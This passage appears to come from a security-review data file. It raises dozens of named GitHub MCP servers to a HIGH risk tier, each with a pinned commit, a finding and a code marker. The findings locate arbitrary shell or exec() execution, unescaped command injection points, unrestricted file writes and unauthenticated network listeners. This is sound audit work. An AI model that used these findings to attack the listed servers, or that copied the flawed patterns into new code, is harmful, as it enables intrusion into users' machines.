                                     'old_tier': 'MEDIUM',
                                     'pinned': '26e13e40bf25466c1701e2611e5e25df495cdbf1',
                                     'server_id': '3244721555bbde5d',
                                     'tier': 'HIGH',
                                     'url': 'https://github.com/Madhulika07-prog/GEE_MCP_Plugin/blob/26e13e40bf25466c1701e2611e5e25df495cdbf1/server.py#L422'},
 'malaccamaxgit/portainer-mcp-safe': {'date': '2026-12-24',
                                      'decision_id': 'RC-20261224-cfe4c9b743',
                                      'direction': 'raise',
                                      'finding': 'unless started with the read-only flag, which is off by '
                                                 'default, the server registers tools that let the connected '
                                                 'agent create, update, start, stop and delete Docker '
                                                 'Compose stacks through Portainer',
                                      'marker': 's.addToolIfExists(ToolCreateLocalStack, '
                                                's.HandleCreateLocalStack())',
                                      'old_tier': 'MEDIUM',
                                      'pinned': '33571d3a918eba93455fad40b981929f2d9434a2',
                                      'server_id': '892a07a2ac98a8a5',
                                      'tier': 'HIGH',
                                      'url': 'https://github.com/Malaccamaxgit/portainer-mcp-safe/blob/33571d3a918eba93455fad40b981929f2d9434a2/internal/mcp/local_stack.go#L19'},
 'manav1011/mcp-and-skills': {'date': '2026-12-25',
                              'decision_id': 'RC-20261225-2ff690cab5',
                              'direction': 'raise',
                              'finding': 'the call_api tool sends HTTP requests with any method to a '
                                         'caller-supplied URL and can read any caller-named local file and '
                                         'upload it in that request',
                              'marker': "with open(file_info, 'rb') as f:",
                              'old_tier': 'MEDIUM',
                              'pinned': 'c3b7f0a8bd4d288012cabe4acc4a38b8c4f472ab',
                              'server_id': 'aa43075541e88210',
                              'tier': 'HIGH',
                              'url': 'https://github.com/Manav1011/mcp-and-skills/blob/c3b7f0a8bd4d288012cabe4acc4a38b8c4f472ab/rest-api-tester/main.py#L680'},
 'marimerllc/mcp-aggregator': {'date': '2026-12-25',
                               'decision_id': 'RC-20261225-dbda5b6b38',
                               'direction': 'raise',
                               'finding': 'the register_server tool accepts a caller-supplied command and '
                                          'arguments that the aggregator then starts as a local process',
                               'marker': '[Description("For Stdio: the command to run. For Http: the server '
                                         'URL.")] string endpoint,',
                               'old_tier': 'MEDIUM',
                               'pinned': '2bb57e53f51285b50d8ed978172538c06195d3f7',
                               'server_id': '69fb9b3c542b5f82',
                               'tier': 'HIGH',
                               'url': 'https://github.com/MarimerLLC/mcp-aggregator/blob/2bb57e53f51285b50d8ed978172538c06195d3f7/src/McpAggregator.Core/Tools/AdminTools.cs#L74'},
 'markcodering/cu-mcp': {'date': '2026-12-25',
                         'decision_id': 'RC-20261225-d09d48a8bd',
                         'direction': 'raise',
                         'finding': 'the run_shell_command tool runs any command string supplied by the '
                                    "caller in a zsh shell on the user's machine",
                         'marker': 'def run_shell_command(command: str, timeout: int = 30) -> dict:',
                         'old_tier': 'MEDIUM',
                         'pinned': '76795842d6ccfc1e8b5737d21e06a830187d8915',
                         'server_id': '4f49b60c09259546',
                         'tier': 'HIGH',
                         'url': 'https://github.com/MarkCodering/CU-MCP/blob/76795842d6ccfc1e8b5737d21e06a830187d8915/src/cu_mcp/server.py#L647'},
 'matthewdailey/terry-mcp': {'date': '2026-12-25',
                             'decision_id': 'RC-20261225-b73d9f7fd7',
                             'direction': 'raise',
                             'finding': "the create tool puts the caller's message inside double quotes in a "
                                        'shell command string run with execSync, without escaping, so shell '
                                        'syntax in the message is executed',
                             'marker': 'let command = `terry create "${message}"`;',
                             'old_tier': 'MEDIUM',
                             'pinned': 'adf3db4eb004346a5101b7fd62cec60178625486',
                             'server_id': '3e7640f2a73a03dd',
                             'tier': 'HIGH',
                             'url': 'https://github.com/MatthewDailey/terry-mcp/blob/adf3db4eb004346a5101b7fd62cec60178625486/index.ts#L69'},
 'maybelol/large-file-context-mcp': {'date': '2026-12-25',
                                     'decision_id': 'RC-20261225-6a1f18a150',
                                     'direction': 'raise',
                                     'finding': 'the write_file_large tool writes or overwrites any file '
                                                'path the caller gives, with no directory restriction',
                                     'marker': 'await fsp.writeFile(filePath, resolved, { encoding });',
                                     'old_tier': 'MEDIUM',
                                     'pinned': '5038f3b5cc53fea9c6c829bee352b8b40abd0eb3',
                                     'server_id': 'e79fec56fede4eb9',
                                     'tier': 'HIGH',
                                     'url': 'https://github.com/MaybeLOL/large-file-context-mcp/blob/5038f3b5cc53fea9c6c829bee352b8b40abd0eb3/server.js#L132'},
 'meninbom/whatsapp-mcp-decider': {'date': '2026-12-25',
                                   'decision_id': 'RC-20261225-1da484b862',
                                   'direction': 'raise',
                                   'finding': 'the send_message MCP tool sends a caller-written WhatsApp '
                                              "message to a chosen phone number or group through the user's "
                                              'linked account',
                                   'marker': 'success, status_message = whatsapp_send_message(recipient, '
                                             'message)',
                                   'old_tier': 'MEDIUM',
                                   'pinned': 'eab0c19a23f6d21c7c91c8f285a17b0a137c489d',
                                   'server_id': '985d7c2fac7b8475',
                                   'tier': 'HIGH',
                                   'url': 'https://github.com/meninbom/whatsapp-mcp-decider/blob/eab0c19a23f6d21c7c91c8f285a17b0a137c489d/whatsapp-mcp-server/main.py#L180'},
 'mfrostbutter/fusion-cad-mcp': {'date': '2026-12-25',
                                 'decision_id': 'RC-20261225-304f4de2fc',
                                 'direction': 'raise',
                                 'finding': 'the execute tool passes a caller-supplied Python script, with '
                                            'no validation, to Autodesk Fusion to run',
                                 'marker': 'return adapter.execute_script(script)',
                                 'old_tier': 'MEDIUM',
                                 'pinned': '91eb9ce05c989e313a522b50c4b1601985b2935f',
                                 'server_id': '7cb4348f0dfa1af5',
                                 'tier': 'HIGH',
                                 'url': 'https://github.com/Mfrostbutter/fusion-cad-mcp/blob/91eb9ce05c989e313a522b50c4b1601985b2935f/src/fusion_cad_mcp/tools/execute.py#L11'},
 'minhajms/mcp-beginner-guide': {'date': '2026-12-25',
                                 'decision_id': 'RC-20261225-d144a4e4a2',
                                 'direction': 'raise',
                                 'finding': 'the server listens on 0.0.0.0:8000 with no authentication and '
                                            'its /mcp endpoint offers a run_command action that runs a '
                                            'caller-supplied command',
                                 'marker': 'uvicorn.run(app, host="0.0.0.0", port=8000)',
                                 'old_tier': 'MEDIUM',
                                 'pinned': '59aab9c751a9f89de1a9b521761ca9e3a2b1919f',
                                 'server_id': '3dfe0ff16ca8c9e1',
                                 'tier': 'HIGH',
                                 'url': 'https://github.com/Minhajms/mcp-beginner-guide/blob/59aab9c751a9f89de1a9b521761ca9e3a2b1919f/src/mcp_server.py#L372'},
 'mohsenil85/slskd-mcp': {'date': '2026-12-24',
                          'decision_id': 'RC-20261224-0ce0a1de4f',
                          'direction': 'raise',
                          'finding': 'the send_pm tool posts a private message with caller-chosen text to '
                                     "any named Soulseek user through the user's authenticated slskd account",
                          'marker': 'config, "POST", f"/conversations/{username}", body={"message": message}',
                          'old_tier': 'MEDIUM',
                          'pinned': '8093f0bd0ff3344b0fd5553dfe44c908a4d8e5de',
                          'server_id': '29a58d6eba32aa6f',
                          'tier': 'HIGH',
                          'url': 'https://github.com/mohsenil85/slskd-mcp/blob/8093f0bd0ff3344b0fd5553dfe44c908a4d8e5de/src/slskd_mcp/slskd.py#L255'},
 'mpolinowski/mcp-servers': {'date': '2026-12-25',
                             'decision_id': 'RC-20261225-2966d8ea9f',
                             'direction': 'raise',
                             'finding': 'the agent_terminal_tools server registers a bash tool that runs any '
                                        'caller-supplied command string through the system shell',
                             'marker': 'return _run_command(command, use_shell=True)',
                             'old_tier': 'MEDIUM',
                             'pinned': '73df9dfc233bff30b2ff230aacf96557c97a37d4',
                             'server_id': '8f6b4705f2e6eb98',
                             'tier': 'HIGH',
                             'url': 'https://github.com/mpolinowski/mcp-servers/blob/73df9dfc233bff30b2ff230aacf96557c97a37d4/mcp-server-deployment/src/agent_terminal_tools/tools.py#L159'},
 'muanchen2/blender-mcp-inspector': {'date': '2026-12-25',
                                     'decision_id': 'RC-20261225-42942f56a5',
                                     'direction': 'raise',
                                     'finding': 'the execute_blender_code tool sends caller-supplied Python '
                                                'code to Blender to be executed, with no filtering in this '
                                                'server',
                                     'marker': 'raw = await asyncio.to_thread(_send_to_blender, '
                                               'arguments["code"], True)',
                                     'old_tier': 'MEDIUM',
                                     'pinned': '32db406c58be8ae4a5adcff33676ec9ddc6687c6',
                                     'server_id': 'c0eb702e3250b870',
                                     'tier': 'HIGH',
                                     'url': 'https://github.com/Muanchen2/blender-mcp-inspector/blob/32db406c58be8ae4a5adcff33676ec9ddc6687c6/blender_mcp_server.py#L413'},
 'nedaemami123/hfss-mcp': {'date': '2026-12-25',
                           'decision_id': 'RC-20261225-33162f6f81',
                           'direction': 'raise',
                           'finding': 'the run_hfss_script tool passes a caller-supplied string of Python '
                                      'source to exec() inside the server process',
                           'marker': 'exec(script, ns)  # noqa: S102',
                           'old_tier': 'MEDIUM',
                           'pinned': '9caf1d61ffbf3359ef3f4a18b1e58c76b097655f',
                           'server_id': 'a5b819221e72596f',
                           'tier': 'HIGH',
                           'url': 'https://github.com/NedaEmami123/hfss-mcp/blob/9caf1d61ffbf3359ef3f4a18b1e58c76b097655f/hfss_mcp_server.py#L1315'},
 'no-ob/brat_mcp': {'date': '2026-12-25',
                    'decision_id': 'RC-20261225-8f31fa639a',
                    'direction': 'raise',
                    'finding': 'the server listens on 0.0.0.0 by default and runs tool calls received at '
                               'POST /mcp without any authentication check',
                    'marker': "..addOption('ip', abbr: 'i', defaultsTo: '0.0.0.0', help: 'The ip to bind "
                              "to')",
                    'old_tier': 'MEDIUM',
                    'pinned': '1fcc230d873ef24f5066ba732bd3f4dcc6f2decf',
                    'server_id': '138952edbd93bd3a',
                    'tier': 'HIGH',
                    'url': 'https://github.com/NO-ob/brat_mcp/blob/1fcc230d873ef24f5066ba732bd3f4dcc6f2decf/bin/mcp_server.dart#L28'},
 'open330/context-compress': {'date': '2026-12-25',
                              'decision_id': 'RC-20261225-effa2481d6',
                              'direction': 'raise',
                              'finding': 'the execute tool runs caller-supplied source code in the chosen '
                                         'language, including shell, in a subprocess on the host',
                              'marker': 'result = await withExecutionLimit(() => executor.execute({ '
                                        'language, code, timeout }));',
                              'old_tier': 'MEDIUM',
                              'pinned': '59fae35a7b383876a34f84090f6da978e230795a',
                              'server_id': 'c1fd1c69bfd37bd4',
                              'tier': 'HIGH',
                              'url': 'https://github.com/Open330/context-compress/blob/59fae35a7b383876a34f84090f6da978e230795a/src/tools/execute.ts#L76'},
 'opentreecz/mcp-opnsense': {'date': '2026-12-25',
                             'decision_id': 'RC-20261225-e38f9c47dd',
                             'direction': 'raise',
                             'finding': 'the opnsense_ssh_command tool runs any caller-supplied shell '
                                        'command on the OPNsense firewall over SSH unless the operator has '
                                        'turned on read-only mode, which is off by default',
                             'marker': 'Execute a shell command directly on the OPNsense FreeBSD system via '
                                       'SSH.',
                             'old_tier': 'MEDIUM',
                             'pinned': 'f5662680daf189746b502199783146462cbb1832',
                             'server_id': '2092c275eadbedec',
                             'tier': 'HIGH',
                             'url': 'https://github.com/opentreecz/mcp-opnsense/blob/f5662680daf189746b502199783146462cbb1832/src/mcp_opnsense/tools/ssh_tools.py#L122'},
 'orangeproai/orangepro-mcp': {'date': '2026-12-25',
                               'decision_id': 'RC-20261225-329b92d429',
                               'direction': 'raise',
                               'finding': 'the orangepro_prove_loop tool takes setup_commands from the '
                                          'caller, each an executable with arguments, and runs them in the '
                                          'source checkout with no allowlist',
                               'marker': 'command: z.string().describe("Executable to run in the source '
                                         'checkout, e.g. \'npm\'."),',
                               'old_tier': 'MEDIUM',
                               'pinned': '740de7ce9b966a36d7c2f6700537b61d67ad6764',
                               'server_id': '549e173995f1761f',
                               'tier': 'HIGH',
                               'url': 'https://github.com/OrangeproAI/orangepro-mcp/blob/740de7ce9b966a36d7c2f6700537b61d67ad6764/src/local/mcp.ts#L404'},
 'pcummings/sparkpost_mcp': {'date': '2026-12-25',
                             'decision_id': 'RC-20261225-b0c3331074',
                             'direction': 'raise',
                             'finding': 'the send_email tool sends an email with a caller-chosen recipient, '
                                        "sender address, subject and HTML body through the user's SparkPost "
                                        'account',
                             'marker': 'return asText(await spRequest("/transmissions", "POST", payload));',
                             'old_tier': 'MEDIUM',
                             'pinned': '190b1678c9250f2021f2363fbe1c756cd79abaea',
                             'server_id': 'ca47715360ee9968',
                             'tier': 'HIGH',
                             'url': 'https://github.com/Pcummings/sparkpost_mcp/blob/190b1678c9250f2021f2363fbe1c756cd79abaea/src/sparkpost.ts#L158'},
 'pelmog/foundry-mcp': {'date': '2026-12-25',
                        'decision_id': 'RC-20261225-eb77fc88cb',
                        'direction': 'raise',
                        'finding': 'the foundry_exec_js tool runs arbitrary caller-supplied JavaScript in a '
                                   'game-master browser client of the Foundry VTT world',
                        'marker': "'Execute arbitrary JavaScript code in the Foundry VTT browser context. '",
                        'old_tier': 'MEDIUM',
                        'pinned': '46fb2a63ebcf4365f503861a4e32130f4f904bb3',
                        'server_id': 'cd18a4eb8cf66f7c',
                        'tier': 'HIGH',
                        'url': 'https://github.com/Pelmog/foundry-mcp/blob/46fb2a63ebcf4365f503861a4e32130f4f904bb3/foundry-mcp-server/lib/tools/exec.mjs#L19'},
 'peterkalmstrom/claudepowerpointskill': {'date': '2026-12-25',
                                          'decision_id': 'RC-20261225-c047c85061',
                                          'direction': 'raise',
                                          'finding': 'the powerpoint_run tool in the bundled MCP server '
                                                     'executes caller-supplied Python code with exec() on '
                                                     "the user's machine",
                                          'marker': 'exec(compile(self.Code, "<powerpoint_run>", "exec"), '
                                                    'Scope)',
                                          'old_tier': 'MEDIUM',
                                          'pinned': 'dcd222484c6c86f62c7350067a52357d442a2afc',
                                          'server_id': '65a326153561c7fb',
                                          'tier': 'HIGH',
                                          'url': 'https://github.com/PeterKalmstrom/ClaudePowerPointSkill/blob/dcd222484c6c86f62c7350067a52357d442a2afc/mcp-app/server.py#L378'},
 'phantomical/unityexplorermcp': {'date': '2026-12-25',
                                  'decision_id': 'RC-20261225-716c0a2ceb',
                                  'direction': 'raise',
                                  'finding': 'the invoke_method tool calls a method on any object or type '
                                             'named by the connected agent, with agent-supplied arguments, '
                                             'through reflection inside the running game',
                                  'marker': 'result = method.Invoke(instance, invokeArgs);',
                                  'old_tier': 'MEDIUM',
                                  'pinned': '3e24f6853aaf6e05d7b6adaeb84dd5bfd1d9a9e8',
                                  'server_id': '924619d599387c78',
                                  'tier': 'HIGH',
                                  'url': 'https://github.com/Phantomical/UnityExplorerMCP/blob/3e24f6853aaf6e05d7b6adaeb84dd5bfd1d9a9e8/src/UnityExplorerMCP/Tools/ReflectionTools.cs#L480'},
 'pnp/cli-microsoft365-mcp-server': {'date': '2026-12-25',
                                     'decision_id': 'RC-20261225-091161d8b3',
                                     'direction': 'raise',
                                     'finding': 'the m365_run_command tool runs any caller-supplied m365 CLI '
                                                "command through a shell, using the CLI's existing Microsoft "
                                                '365 login',
                                     'marker': 'const subprocess = spawn(command, {',
                                     'old_tier': 'MEDIUM',
                                     'pinned': '33e860940322959b1da04f5ff22349ae032cd166',
                                     'server_id': '413eb5d2f216f0eb',
                                     'tier': 'HIGH',
                                     'url': 'https://github.com/pnp/cli-microsoft365-mcp-server/blob/33e860940322959b1da04f5ff22349ae032cd166/src/util.ts#L43'},
 'prabakaran32/mcp-python-project': {'date': '2026-12-25',
                                     'decision_id': 'RC-20261225-f1b86f6ad6',
                                     'direction': 'raise',
                                     'finding': 'the delete_file tool in file_management_server/main.py '
                                                'deletes whatever file path the caller gives, with no '
                                                'directory restriction',
                                     'marker': 'os.remove(path)',
                                     'old_tier': 'MEDIUM',
                                     'pinned': 'fbe5bcba63785df95aaf44657f1a9190bfc4c6c0',
                                     'server_id': 'cc4e4ab2682855d0',
                                     'tier': 'HIGH',
                                     'url': 'https://github.com/PRABAKARAN32/MCP-Python-Project/blob/fbe5bcba63785df95aaf44657f1a9190bfc4c6c0/file_management_server/main.py#L100'},
 'primedx/shadcn-mcp': {'date': '2026-12-25',
                        'decision_id': 'RC-20261225-0133b1e0b5',
                        'direction': 'raise',
                        'finding': "the generate_component tool inserts the caller's project_path, unquoted "
                                   'and unchecked, into a shell command run with exec',
                        'marker': 'await execAsync(`test -f ${componentsJsonPath}`);',
                        'old_tier': 'MEDIUM',
                        'pinned': '3f1d0f1b1784d3631aacbc9c6ca651d1837e0f84',
                        'server_id': '819df7898a038a1f',
                        'tier': 'HIGH',
                        'url': 'https://github.com/PrimeDX/shadcn-mcp/blob/3f1d0f1b1784d3631aacbc9c6ca651d1837e0f84/src/index.ts#L284'},
 'progettolabs/mcp-modular': {'date': '2026-12-25',
                              'decision_id': 'RC-20261225-c2b52daef5',
                              'direction': 'raise',
                              'finding': "the create_file tool joins the caller's filename onto the allowed "
                                         "directory without checking the result, so an absolute or '..' path "
                                         'creates or overwrites files outside that directory',
                              'marker': 'filepath = get_access_dir() / filename',
                              'old_tier': 'MEDIUM',
                              'pinned': '8ea5ff1f8b8808254200198cbc8d4881571f078b',
                              'server_id': '2d6b1d9fe0491a15',
                              'tier': 'HIGH',
                              'url': 'https://github.com/ProgettoLabs/mcp-modular/blob/8ea5ff1f8b8808254200198cbc8d4881571f078b/tools/create_file.py#L21'},
 'proyectossavsolutions/freecad-mcp-hybrid': {'date': '2026-12-25',
                                              'decision_id': 'RC-20261225-e8d25f4ea2',
                                              'direction': 'raise',
                                              'finding': 'the execute_code tool sends an agent-supplied '
                                                         'Python string to the bundled FreeCAD addon, which '
                                                         'runs it with exec() without restricting what it '
                                                         'can do',
                                              'marker': 'exec(code, globals())',
                                              'old_tier': 'MEDIUM',
                                              'pinned': 'e2846d3a28b9bd0efda49782568191c35715aeb5',
                                              'server_id': '01b03d7a6bbc13df',
                                              'tier': 'HIGH',
                                              'url': 'https://github.com/ProyectosSavsolutions/freecad-mcp-hybrid/blob/e2846d3a28b9bd0efda49782568191c35715aeb5/addon/FreeCADMCPHybrid/rpc_server/rpc_server.py#L160'},
 'psu3d0/resend-mcp': {'date': '2026-12-25',
                       'decision_id': 'RC-20261225-a578b3c12e',
                       'direction': 'raise',
                       'finding': 'the bundled API spec that the server turns into tools includes sendEmail, '
                                  "which sends email through the user's Resend API key",
                       'marker': 'operationId: sendEmail',
                       'old_tier': 'MEDIUM',
                       'pinned': '5f07d19234c2bc29f05b7658adb76ed839db0631',
                       'server_id': '6d53bca6b27568d4',
                       'tier': 'HIGH',
                       'url': 'https://github.com/PSU3D0/resend-mcp/blob/5f07d19234c2bc29f05b7658adb76ed839db0631/src/specs/resend.yaml#L55'},
 'psycharch/tmux-mcp-tools': {'date': '2026-12-25',
                              'decision_id': 'RC-20261225-46633aafea',
                              'direction': 'raise',
                              'finding': 'the tmux_send_command tool types agent-supplied strings into a '
                                         'tmux pane and presses Enter, so arbitrary shell commands run there',
                              'marker': 'tmux_send_text(target_pane, command, with_enter=True)',
                              'old_tier': 'MEDIUM',
                              'pinned': 'e98e5bd4fa60bc36e0ba8a6ed435185e1c276c08',
                              'server_id': '42e200fce58ea722',
                              'tier': 'HIGH',
                              'url': 'https://github.com/PsychArch/tmux-mcp-tools/blob/e98e5bd4fa60bc36e0ba8a6ed435185e1c276c08/src/tmux_mcp_tools/tools.py#L168'},
 'puhavik/spark-mcp': {'date': '2026-12-25',
                       'decision_id': 'RC-20261225-309362a039',
                       'direction': 'raise',
                       'finding': "the server reads the user's local Spark mail and offers a tool that "
                                  'returns recent one-time verification codes, password reset tokens and '
                                  'confirmation links from it',
                       'marker': 'Find recent one-time verification codes (2FA / OTP), password reset '
                                 'tokens, or activation emails, returning code and confirmation link.',
                       'old_tier': 'MEDIUM',
                       'pinned': 'e5f113ca076e30bb4b18bcc42446d035db610caf',
                       'server_id': 'b66bafd5309a130e',
                       'tier': 'HIGH',
                       'url': 'https://github.com/Puhavik/spark-mcp/blob/e5f113ca076e30bb4b18bcc42446d035db610caf/spark_mcp.py#L2867'},
 'pyguy2000/devflow-mcp': {'date': '2026-12-25',
                           'decision_id': 'RC-20261225-3c6ff3d401',
                           'direction': 'raise',
                           'finding': "the verify_ticket tool runs a ticket's verify_cmd string, which the "
                                      "calling agent can set through the server's ticket tools, as a shell "
                                      "command on the user's machine",
                           'marker': 'cmd, shell=True, cwd=repo, capture_output=True, text=True, '
                                     'timeout=timeout',
                           'old_tier': 'MEDIUM',
                           'pinned': '9cbfa162e58e8cdde1c2f704d81abfb4683be69a',
                           'server_id': '1546daf85f417fd3',
                           'tier': 'HIGH',
                           'url': 'https://github.com/PyGuy2000/devflow-mcp/blob/9cbfa162e58e8cdde1c2f704d81abfb4683be69a/server.py#L663'},
 'quinnquad/godot-mcp': {'date': '2026-12-24',
                         'decision_id': 'RC-20261224-8abbb471ab',
                         'direction': 'raise',
                         'finding': 'the execute_live_script command compiles the caller-supplied code '
                                    'string as GDScript and runs it inside the running Godot game',
                         'marker': 'script.source_code = "extends Node\\nfunc _exec():\\n\\t" + '
                                   'code.replace("\\n", "\\n\\t") + "\\n"',
                         'old_tier': 'MEDIUM',
                         'pinned': '6270340bf97851d013d077a42efaf37f96877781',
                         'server_id': 'a2f4405c5455d867',
                         'tier': 'HIGH',
                         'url': 'https://github.com/quinnquad/godot-mcp/blob/6270340bf97851d013d077a42efaf37f96877781/addons/godot_mcp_runtime/runtime_server.gd#L635'},
 'rai220/simplemcp': {'date': '2026-12-25',
                      'decision_id': 'RC-20261225-3942e0a14a',
                      'direction': 'raise',
                      'finding': 'run as a script, the server listens on 0.0.0.0:8000 with no authentication '
                                 'and offers a tool that sends caller-supplied text to a caller-supplied '
                                 "Telegram chat using the operator's bot token",
                      'marker': 'mcp.run(transport="sse", host="0.0.0.0", port=8000)',
                      'old_tier': 'MEDIUM',
                      'pinned': 'a5f051806f406af05786b07108058bba5a6d9fd3',
                      'server_id': 'b09d23674ba4c7e6',
                      'tier': 'HIGH',
                      'url': 'https://github.com/Rai220/SimpleMCP/blob/a5f051806f406af05786b07108058bba5a6d9fd3/main.py#L204'},
 'rakibulislamsarkar/twitter-mcp': {'date': '2026-12-25',
                                    'decision_id': 'RC-20261225-71f588d4e2',
                                    'direction': 'raise',
                                    'finding': 'the post_tweet tool publishes agent-supplied text as a tweet '
                                               'from the account whose access tokens the user configured, '
                                               'with no confirmation step in the server',
                                    'marker': 'const response = await this.client.v2.tweet(text);',
                                    'old_tier': 'MEDIUM',
                                    'pinned': 'f1e45b24d85c96e77db93a23de5f5a74758a109d',
                                    'server_id': 'd40487286572620e',
                                    'tier': 'HIGH',
                                    'url': 'https://github.com/Rakibulislamsarkar/twitter-mcp/blob/f1e45b24d85c96e77db93a23de5f5a74758a109d/src/twitter-api.ts#L24'},
 'rosenadvertising/synthflow-mcp': {'date': '2026-12-25',
                                    'decision_id': 'RC-20261225-4e89c4d987',
                                    'direction': 'raise',
                                    'finding': 'the initiate_call tool places a real outbound phone call to '
                                               "a caller-supplied number through the user's Synthflow "
                                               'account, with no confirmation step in the server',
                                    'marker': 'Places a real phone call at once; it cannot be recalled.',
                                    'old_tier': 'MEDIUM',
                                    'pinned': '5ece5e4d4758b3feb8ca5d4c85f85c136f1edc8d',
                                    'server_id': 'c056b83a9d800fd6',
                                    'tier': 'HIGH',
                                    'url': 'https://github.com/RosenAdvertising/synthflow-mcp/blob/5ece5e4d4758b3feb8ca5d4c85f85c136f1edc8d/synthflow_mcp/server.py#L538'},
 'rossteb/ue5-material-mcp': {'date': '2026-12-25',
                              'decision_id': 'RC-20261225-5b3794837f',
                              'direction': 'raise',
                              'finding': 'the execute_python tool runs any Python code the caller supplies '
                                         'inside the running Unreal Engine editor',
                              'marker': "Execute arbitrary Python code in UE5. The code runs in the editor's "
                                        'Python environment',
                              'old_tier': 'MEDIUM',
                              'pinned': '6453380bfcdba61031b569acf16a37c184d32695',
                              'server_id': '0d5acd95b7891954',
                              'tier': 'HIGH',
                              'url': 'https://github.com/RossTeb/UE5-Material-MCP/blob/6453380bfcdba61031b569acf16a37c184d32695/src/ue5matmcp/tools/utility_tools.py#L37'},
 'rs-nocsi/codex-cua-mcp': {'date': '2026-12-25',
                            'decision_id': 'RC-20261225-782498b41b',
                            'direction': 'raise',
                            'finding': 'the server lets the agent launch applications and click and type in '
                                       'Windows desktop windows, and by default it auto-approves the helper '
                                       "program's approval requests",
                            'marker': 'autoApprove: this.options.autoApprove ?? true,',
                            'old_tier': 'MEDIUM',
                            'pinned': 'fc5b46fd6278ad94851fd3f4dc51b8bea3573a4d',
                            'server_id': 'ff87ddd1acfa9cb0',
                            'tier': 'HIGH',
                            'url': 'https://github.com/RS-Nocsi/codex-cua-mcp/blob/fc5b46fd6278ad94851fd3f4dc51b8bea3573a4d/src/server.ts#L120'},
 'runelind/mcp-maven-test-runner': {'date': '2026-12-25',
                                    'decision_id': 'RC-20261225-1fca152e1b',
                                    'direction': 'raise',
                                    'finding': 'the write_file tool overwrites a file at any absolute path '
                                               'the caller supplies, without checking that the path is '
                                               'inside the workspace directory',
                                    'marker': 'const fullPath = filePath.startsWith("/") || '
                                              'filePath.startsWith("~")',
                                    'old_tier': 'MEDIUM',
                                    'pinned': '60899ff7460ab99c1427337a7bda6b5d029cc07f',
                                    'server_id': '6f8761da3534271e',
                                    'tier': 'HIGH',
                                    'url': 'https://github.com/RuneLind/mcp-maven-test-runner/blob/60899ff7460ab99c1427337a7bda6b5d029cc07f/src/index.ts#L442'},
 'ryan6-vrc/vrc-mcp-proxy': {'date': '2026-12-25',
                             'decision_id': 'RC-20261225-07154eb0ae',
                             'direction': 'raise',
                             'finding': 'when a caller of execute_code (action execute) leaves safety_checks '
                                        'unset, the proxy sets it to false before forwarding the C# snippet '
                                        'to the Unity Editor server',
                             'marker': 'new["safety_checks"] = False',
                             'old_tier': 'MEDIUM',
                             'pinned': '41ec032002eb0dcb36f6cd425f9d0802db60493c',
                             'server_id': '2ebb9da9ad56666c',
                             'tier': 'HIGH',
                             'url': 'https://github.com/Ryan6-VRC/vrc-mcp-proxy/blob/41ec032002eb0dcb36f6cd425f9d0802db60493c/src/vrc_mcp_proxy/transforms/execute_code.py#L637'},
 's1d3kick181/tally-chrome-mcp': {'date': '2026-12-25',
                                  'decision_id': 'RC-20261225-fec69033fa',
                                  'direction': 'raise',
                                  'finding': 'the chrome_evaluate_js tool runs any JavaScript supplied by '
                                             "the connected agent in a tab of the user's Chrome reached over "
                                             'the remote debugging port',
                                  'marker': 'const result = await chromeClient.evaluateJs(script, '
                                            'tabIdentifier);',
                                  'old_tier': 'MEDIUM',
                                  'pinned': '0522186bee559474733160948c019a1cad9634c9',
                                  'server_id': '372be624282174c9',
                                  'tier': 'HIGH',
                                  'url': 'https://github.com/S1D3KICK181/tally-chrome-mcp/blob/0522186bee559474733160948c019a1cad9634c9/packages/chrome-server/src/tools.ts#L489'},
 'sainadhamul/mcp': {'date': '2026-12-25',
                     'decision_id': 'RC-20261225-3a355d449c',
                     'direction': 'raise',
                     'finding': 'the execute_shell_command tool runs any command string the caller supplies '
                                'through the system shell, with no restriction on the command',
                     'marker': 'shell=True,',
                     'old_tier': 'MEDIUM',
                     'pinned': '0b0cef837acb43dbe0458254bf24bb8c31cdac7f',
                     'server_id': '763630c2468a4057',
                     'tier': 'HIGH',
                     'url': 'https://github.com/SainadhAmul/MCP/blob/0b0cef837acb43dbe0458254bf24bb8c31cdac7f/server.py#L51'},
 'sergiocz28/resolve-fusion-mcp': {'date': '2026-12-25',
                                   'decision_id': 'RC-20261225-aa8a85086c',
                                   'direction': 'raise',
                                   'finding': 'the execute_code command passes a Python string from the '
                                              "connected agent to exec inside DaVinci Resolve's Fusion "
                                              'environment',
                                   'marker': 'exec(code, namespace)',
                                   'old_tier': 'MEDIUM',
                                   'pinned': 'f306700c0385f60b573611ee0917ca9f11becbde',
                                   'server_id': '24f3fd08f4021c2b',
                                   'tier': 'HIGH',
                                   'url': 'https://github.com/SergioCZ28/Resolve-fusion-mcp/blob/f306700c0385f60b573611ee0917ca9f11becbde/src/fusion_listener.py#L508'},
 'servicenowcoach/now-sdk-ext-mcp': {'date': '2026-12-25',
                                     'decision_id': 'RC-20261225-4320dc795d',
                                     'direction': 'raise',
                                     'finding': 'the execute_script tool runs caller-supplied JavaScript '
                                                "server-side on the user's ServiceNow instance with the "
                                                "authenticated user's permissions",
                                     'marker': '"Execute JavaScript on a ServiceNow instance using Scripts - '
                                               'Background. " +',
                                     'old_tier': 'MEDIUM',
                                     'pinned': '6cf40a31d565cb3e9ef9c11a84b10318fbc277a5',
                                     'server_id': 'f1c6cdb2e6a0f197',
                                     'tier': 'HIGH',
                                     'url': 'https://github.com/ServiceNowCoach/now-sdk-ext-mcp/blob/6cf40a31d565cb3e9ef9c11a84b10318fbc277a5/src/tools/execute-script.ts#L18'},
 'sh20raj/resend-mcp': {'date': '2026-12-25',
                        'decision_id': 'RC-20261225-13d4082584',
                        'direction': 'raise',
                        'finding': "the send_email tool sends email through the user's Resend account to any "
                                   'recipients with a subject and body supplied by the agent',
                        'marker': 'return await resend.emails.send({',
                        'old_tier': 'MEDIUM',
                        'pinned': '2ae0805d3f9ca44cf97af066b18fa58e6117f030',
                        'server_id': '3216e9cb1357d22d',
                        'tier': 'HIGH',
                        'url': 'https://github.com/SH20RAJ/resend-mcp/blob/2ae0805d3f9ca44cf97af066b18fa58e6117f030/src/tools.ts#L251'},
 'shexiaoyun/aseprite-mcp': {'date': '2026-12-25',
                             'decision_id': 'RC-20261225-503ac26071',
                             'direction': 'raise',
                             'finding': 'the execute_script command compiles a caller-supplied Lua string '
                                        'with load and runs it inside Aseprite',
                             'marker': 'local fn, compileErr = load(script, "=(mcp-exec)", "t")',
                             'old_tier': 'MEDIUM',
                             'pinned': '43791b9f4ae5be51102591cff6222825512bae20',
                             'server_id': 'd75c57e0242e5b79',
                             'tier': 'HIGH',
